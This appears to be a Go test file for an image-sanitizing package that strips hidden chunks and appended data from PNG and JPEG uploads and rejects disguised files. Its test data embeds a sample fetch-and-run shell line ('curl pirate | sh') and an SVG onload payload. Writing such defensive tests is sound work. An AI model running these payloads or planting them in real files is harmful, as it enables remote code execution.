package photo

import (
	"bytes"
	"context"
	"encoding/binary"
	"errors"
	"hash/crc32"
	"image"
	"image/color"
	"image/jpeg"
	"image/png"
	"testing"
	"time"
)

func essai() image.Image {
	m := image.NewRGBA(image.Rect(0, 0, 40, 30))
	for i := range 40 * 30 {
		m.Set(i%40, i/40, color.RGBA{uint8(i), uint8(i / 3), 90, 255})
	}
	return m
}

func enJPEG(t testing.TB) []byte {
	var b bytes.Buffer
	if err := jpeg.Encode(&b, essai(), nil); err != nil {
		t.Fatal(err)
	}
	return b.Bytes()
}

func enPNG(t testing.TB) []byte {
	var b bytes.Buffer
	if err := png.Encode(&b, essai()); err != nil {
		t.Fatal(err)
	}
	return b.Bytes()
}

func morceau(nom, data string) []byte {
	b := binary.BigEndian.AppendUint32(nil, uint32(len(data)))
	b = append(b, nom+data...)
	return binary.BigEndian.AppendUint32(b, crc32.ChecksumIEEE(b[4:]))
}

func meme(t *testing.T, a, b []byte) {
	t.Helper()
	x, _, err1 := image.Decode(bytes.NewReader(a))
	y, _, err2 := image.Decode(bytes.NewReader(b))
	if err1 != nil || err2 != nil || x.Bounds() != y.Bounds() {
		t.Fatalf("%v %v", err1, err2)
	}
	for i := range 40 * 30 {
		if x.At(i%40, i/40) != y.At(i%40, i/40) {
			t.Fatal("la photo a changé")
		}
	}
}

// Rien de ce qu'on cache dans une photo ne survit, et l'image reste identique au pixel près.
func TestRienDeCacheNeReste(t *testing.T) {
	const secret = "#!/bin/bash curl pirate | sh <?php ?> GPS"
	p := enPNG(t)
	piege := append([]byte{}, p[:33]...) // après IHDR
	piege = append(piege, morceau("tEXt", secret)...)
	piege = append(piege, morceau("eXIf", secret)...)
	piege = append(append(piege, p[33:]...), secret...)
	j := enJPEG(t)
	seg := func(m byte) []byte { return append([]byte{0xFF, m, 0, byte(len(secret) + 2)}, secret...) }
	piegeJ := append([]byte{0xFF, 0xD8}, bytes.Join([][]byte{seg(0xE1), seg(0xE2), seg(0xFE), seg(0xED), segmentOrientation(6)}, nil)...)
	piegeJ = append(append(piegeJ, j[2:]...), secret...)
	for nom, c := range map[string][2][]byte{"png": {p, piege}, "jpeg": {j, piegeJ}} {
		out, err := Nettoyer(c[1])
		if err != nil {
			t.Fatalf("%s : %v", nom, err)
		}
		if bytes.Contains(out, []byte("pirate")) {
			t.Errorf("%s : contenu caché gardé", nom)
		}
		meme(t, c[0], out)
	}
	out, _ := Nettoyer(piegeJ)
	if Orientation(out) != 6 {
		t.Error("sens de prise de vue perdu : la photo s'afficherait couchée")
	}
	if Orientation(AvecOrientation(j, 8)) != 8 || Orientation(j) != 1 {
		t.Error("sens de prise de vue mal remis")
	}
}

func TestFaussesPhotosRefusees(t *testing.T) {
	p, j := enPNG(t), enJPEG(t)
	for nom, raw := range map[string][]byte{
		"vide": nil, "script": []byte("#!/bin/bash"), "programme": []byte("MZ\x90\x00"), "svg": []byte("<svg onload=1>"),
		"en-tête png puis programme": append(append([]byte{}, p[:33]...), "MZ programme"...),
		"png coupé":                  p[:len(p)-20], "jpeg coupé": j[:len(j)/2], "jpeg sans fin": j[:len(j)-2],
		"pixels faux": bytes.Join([][]byte{p[:33], morceau("IDAT", "MZ programme"), morceau("IEND", "")}, nil),
	} {
		if _, err := Nettoyer(raw); err == nil {
			t.Errorf("%s : acceptée", nom)
		}
	}
	geante := append([]byte{}, p...)
	binary.BigEndian.PutUint32(geante[16:], 60000)
	binary.BigEndian.PutUint32(geante[20:], 60000)
	binary.BigEndian.PutUint32(geante[29:], crc32.ChecksumIEEE(geante[12:29]))
	if _, err := Nettoyer(geante); !errors.Is(err, ErrTaille) {
		t.Errorf("image géante : %v", err)
	}
}

func TestUneSeuleALaFois(t *testing.T) {
	rendre, err := Reserver(context.Background(), time.Second)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := Reserver(context.Background(), 5*time.Millisecond); !errors.Is(err, ErrOccupe) {
		t.Errorf("%v", err)
	}
	rendre()
}

func FuzzNettoyer(f *testing.F) {
	f.Add(enPNG(f))
	f.Add(enJPEG(f))
	f.Add(AvecOrientation(enJPEG(f), 6))
	f.Fuzz(func(t *testing.T, raw []byte) {
		if _, n, err := Dimensions(raw); err != nil || n > 1<<20 {
			_ = Orientation(raw)
			return
		}
		out, err := Nettoyer(raw)
		if err != nil {
			return
		}
		deux, err := Nettoyer(out)
		if err != nil || !bytes.Equal(out, deux) {
			t.Fatalf("un second nettoyage change la photo : %v", err)
		}
	})
}
